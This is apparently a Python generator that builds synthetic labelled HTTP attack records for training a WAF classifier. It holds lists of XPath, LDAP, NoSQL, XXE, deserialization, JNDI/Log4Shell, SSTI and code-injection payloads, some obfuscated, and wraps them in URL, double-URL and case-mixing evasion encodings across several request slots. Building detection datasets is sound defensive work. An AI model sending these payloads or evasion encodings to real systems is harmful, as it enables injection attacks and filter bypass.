"""First-party multi-slot & multi-encoding WAF signature-coverage generator (`wafi_evasion_synth`).

Reinforces underrepresented long-tail semantic languages (`xpath`, `ldap`, `nosql`,
`xml`, `deser`, `lookup`, `template`, `code`) across diverse HTTP methods and surfaces
(`GET/query`, `POST/form`, `POST/json`, `POST/xml`, `header`) so ML training has
balanced slot and language coverage without Host/UA shortcuts.
"""

from __future__ import annotations

import json
import urllib.parse
from typing import Any, Dict, List, Tuple

from wafi_datasets.generators import register_generator
from wafi_datasets.generators.base import SuiteGenerator


HOSTS = (
    "api.shop-example.net",
    "portal.cloudops.io",
    "app.finledger.org",
    "search.mediahub.dev",
)
UAS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
)

# Defensive OWASP WAF signature-testing patterns for underrepresented long-tail languages
LONGTAIL_PATTERNS: Dict[str, List[Tuple[str, str]]] = {
    "xpath": [
        ("xpath_or", "' or '1'='1' or 'a'='a"),
        ("xpath_bool", "admin' or 1=1 or ''='"),
        ("xpath_wild", "//*[contains(text(),'admin')]"),
        ("xpath_func_len", "' or string-length(name(/*[1]))>0 or '1'='2"),
        ("xpath_func_sub", "' or substring(//user[1]/password,1,1)='a' or ''='"),
        ("xpath_count", "1] | //user/password | //a[1='1"),
        ("xpath_localname", "' and local-name(/*[1])='users' and '1'='1"),
        ("xpath_normspace", "' or normalize-space(//secret)='x' or 'a'='b"),
        ("xpath_ancestor", "']/ancestor::*[1]/*['"),
        ("xpath_union", "1' or count(//node())>0 or '1'='2"),
    ],
    "ldap": [
        ("ldap_wild_or", "*)(|(uid=*))"),
        ("ldap_admin_and", "admin)(&(password=*))"),
        ("ldap_objclass", "*)(objectClass=*)"),
        ("ldap_not", "*)(!(cn=nobody))"),
        ("ldap_nested", "user)(|(mail=*)(uid=admin))"),
        ("ldap_attr", "*)(|(userPassword=*)(sn=*))"),
        ("ldap_true", "*)(|(objectClass=person)(cn=*))"),
        ("ldap_close", "a)(&(objectClass=user)(uid=a*))"),
        ("ldap_hex_esc", "*)(|(uid=\\2a))"),
        ("ldap_multi_or", "x)(|(cn=admin)(cn=root)(uid=0))"),
    ],
    "nosqli": [
        ("nosql_ne", '{"$ne": null}'),
        ("nosql_gt", '{"$gt": ""}'),
        ("nosql_regex", '{"$regex": "^a.*"}'),
        ("nosql_where", '{"$where": "return true"}'),
        ("nosql_or", '{"$or": [{"role": "admin"}, {"active": true}]}'),
        ("nosql_exists", '{"$exists": true}'),
        ("nosql_nin", '{"$nin": ["blocked"]}'),
        ("nosql_expr", '{"$expr": {"$eq": [1, 1]}}'),
        ("nosql_elem", '{"items": {"$elemMatch": {"$gt": 0}}}'),
        ("nosql_js_break", "admin'; return true; var dummy='"),
    ],
    "xxe": [
        ("xxe_entity", '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><r>&xxe;</r>'),
        ("xxe_param", '<!DOCTYPE d [<!ENTITY % ext SYSTEM "http://example.invalid/dtd">%ext;]><d/>'),
        ("xxe_xinclude", '<doc xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hosts"/></doc>'),
        ("xxe_svg", '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><svg>&xxe;</svg>'),
        ("xxe_public", '<!DOCTYPE r PUBLIC "-//W3C//DTD//EN" "http://example.invalid/e.dtd"><r/>'),
        ("xxe_xslt", '<?xml-stylesheet type="text/xsl" href="http://example.invalid/s.xsl"?><a/>'),
    ],
    "deserialization": [
        ("deser_php_obj", 'O:8:"stdClass":1:{s:4:"test";s:5:"value";}'),
        ("deser_php_arr", 'a:2:{i:0;O:11:"DemoHandler":0:{};i:1;s:3:"abc";}'),
        ("deser_java_b64", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=="),
        ("deser_proto_json", '{"__proto__": {"isAdmin": true}}'),
        ("deser_ctor_proto", '{"constructor": {"prototype": {"role": "admin"}}}'),
        ("deser_fastjson", '{"@type": "java.net.Inet4Address", "val": "example.invalid"}'),
        ("deser_yaml_py", "!!python/object/apply:builtins.str ['test']"),
        ("deser_yaml_java", "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader []]"),
    ],
    "jndi": [
        ("jndi_ldap", "${jndi:ldap://example.invalid/test}"),
        ("jndi_rmi", "${jndi:rmi://example.invalid/obj}"),
        ("jndi_dns", "${jndi:dns://example.invalid/q}"),
        ("jndi_lower", "${${lower:j}ndi:${lower:l}dap://example.invalid/a}"),
        ("jndi_default", "${${::-j}${::-n}${::-d}${::-i}:ldap://example.invalid/b}"),
        ("jndi_env", "${${env:BAR:-j}ndi:ldap://example.invalid/c}"),
        ("spel_expr", "#{T(java.lang.String).valueOf(7*7)}"),
        ("ognl_expr", "%{#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS}"),
    ],
    "ssti": [
        ("ssti_jinja", "{{7*7}}"),
        ("ssti_jinja_mro", "{{''.__class__.__mro__[1].__subclasses__()}}"),
        ("ssti_twig", "{{_self.env.display('id')}}"),
        ("ssti_freemarker", "<#assign x=7*7>${x}"),
        ("ssti_velocity", "#set($x=7*7)${x}"),
        ("ssti_erb", "<%= 7 * 7 %>"),
        ("ssti_ssi", "<!--#echo var='DOCUMENT_NAME' -->"),
    ],
    "code_injection": [
        ("code_php_tag", "<?php echo 7*7; ?>"),
        ("code_php_eval", "eval(base64_decode('ZWNobyAxOw=='));"),
        ("code_py_import", "__import__('math').sqrt(49)"),
        ("code_node_cp", "require('child_process').execSync('echo test')"),
        ("code_java_rt", "Runtime.getRuntime().availableProcessors()"),
    ],
}


def _apply_encoding(val: str, mode: str) -> str:
    if mode == "raw":
        return val
    if mode == "url":
        return urllib.parse.quote(val, safe="")
    if mode == "double_url":
        return urllib.parse.quote(urllib.parse.quote(val, safe=""), safe="")
    if mode == "case_mix":
        return "".join(c.upper() if (i % 2 == 0 and c.isalpha()) else c for i, c in enumerate(val))
    return val


@register_generator("wafi_evasion_synth")
class WafiEvasionSynthGenerator(SuiteGenerator):
    description = "Multi-slot, multi-encoding synthetic WAF coverage suite for long-tail semantic languages."

    def generate_records(self) -> List[Dict[str, Any]]:
        out: List[Dict[str, Any]] = []
        idx = 0
        encodings = ("raw", "url", "double_url", "case_mix")
        slots = ("query", "form", "json", "header")

        for atk_cls, patterns in sorted(LONGTAIL_PATTERNS.items()):
            for p_idx, (slug, base_val) in enumerate(patterns):
                for enc in encodings:
                    val = _apply_encoding(base_val, enc)
                    for s_idx, slot in enumerate(slots):
                        idx += 1
                        host = HOSTS[(idx + p_idx) % len(HOSTS)]
                        ua = UAS[(idx + s_idx) % len(UAS)]
                        # Keep same pattern slug in one group so raw/encoded variants never split across train/holdout!
                        grp = f"evsynth:{atk_cls}:{slug}"

                        if atk_cls == "xxe" and slot == "json":
                            # Emit XML body instead of JSON for XXE
                            out.append(
                                {
                                    "case_id": f"{atk_cls}_{slug}_{enc}_xml_{idx}",
                                    "track": "lakehouse",
                                    "label": "attack",
                                    "bucket": "injection_attack",
                                    "attack_class": atk_cls,
                                    "orig_class": f"synth:{atk_cls}:{slug}:{enc}",
                                    "group_id": grp,
                                    "method": "POST",
                                    "uri": "/api/v1/import",
                                    "headers": [
                                        ["Host", host],
                                        ["User-Agent", ua],
                                        ["Content-Type", "application/xml"],
                                    ],
                                    "body": base_val if enc == "raw" else val,
                                }
                            )
                            continue

                        if slot == "query":
                            q = val if enc in ("url", "double_url") else urllib.parse.quote(val, safe="/:?=&'\"<>()[]{}$;|,-_.~")
                            method, uri, hdrs, body = "GET", f"/api/v1/lookup?input={q}", [["Host", host], ["User-Agent", ua]], ""
                        elif slot == "form":
                            b = f"data={urllib.parse.quote_plus(val)}"
                            method, uri, hdrs, body = (
                                "POST",
                                "/api/v1/submit",
                                [
                                    ["Host", host],
                                    ["User-Agent", ua],
                                    ["Content-Type", "application/x-www-form-urlencoded"],
                                ],
                                b,
                            )
                        elif slot == "json":
                            b = val if (enc == "raw" and val.startswith("{") and val.endswith("}")) else json.dumps({"input": val})
                            method, uri, hdrs, body = (
                                "POST",
                                "/api/v1/query",
                                [
                                    ["Host", host],
                                    ["User-Agent", ua],
                                    ["Content-Type", "application/json"],
                                ],
                                b,
                            )
                        else:
                            method, uri, hdrs, body = (
                                "GET",
                                "/api/v1/status",
                                [["Host", host], ["User-Agent", ua], ["X-Custom-Input", val.replace("\r", "").replace("\n", "")]],
                                "",
                            )

                        out.append(
                            {
                                "case_id": f"{atk_cls}_{slug}_{enc}_{slot}_{idx}",
                                "track": "lakehouse",
                                "label": "attack",
                                "bucket": "injection_attack",
                                "attack_class": atk_cls,
                                "orig_class": f"synth:{atk_cls}:{slug}:{enc}",
                                "group_id": grp,
                                "method": method,
                                "uri": uri,
                                "headers": hdrs,
                                "body": body,
                            }
                        )
        return out
